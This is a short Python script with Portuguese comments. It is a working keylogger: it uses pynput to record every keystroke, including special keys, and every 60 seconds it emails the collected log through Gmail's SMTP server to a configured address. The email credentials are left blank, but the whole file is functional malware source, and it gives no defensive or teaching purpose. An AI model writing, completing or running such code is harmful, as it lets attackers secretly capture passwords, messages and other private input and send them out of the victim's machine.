from email.mime.text import MIMEText
from threading import Timer
import smtplib
from pynput import keyboard

# Configurações do email
EMAIL_ORIGEM = ""
EMAIL_DESTINO = ""
SENHA_EMAIL = ""

log = ""


def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg["Subject"] = "dados do key"
        msg["From"] = EMAIL_ORIGEM
        msg["To"] = EMAIL_DESTINO

        try:
            server = smtplib.SMTP("smtp.gmail.com", 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
            server.send_message(msg)
            server.quit()
            log = ""
        except Exception as e:
            print(f"Erro ao enviar email: {e}")

    # Reagenda o envio para daqui a 60 segundos
    Timer(60, enviar_email).start()


def on_press(key):
    global log
    try:
        log += key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif key == keyboard.Key.tab:
            log += "\t"
        elif key == keyboard.Key.backspace:
            log += "[BACKSPACE]"
        elif key == keyboard.Key.esc:
            log += "[ESC]"


# Inicia o listener do teclado e o ciclo de 60s
Timer(60, enviar_email).start()
with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
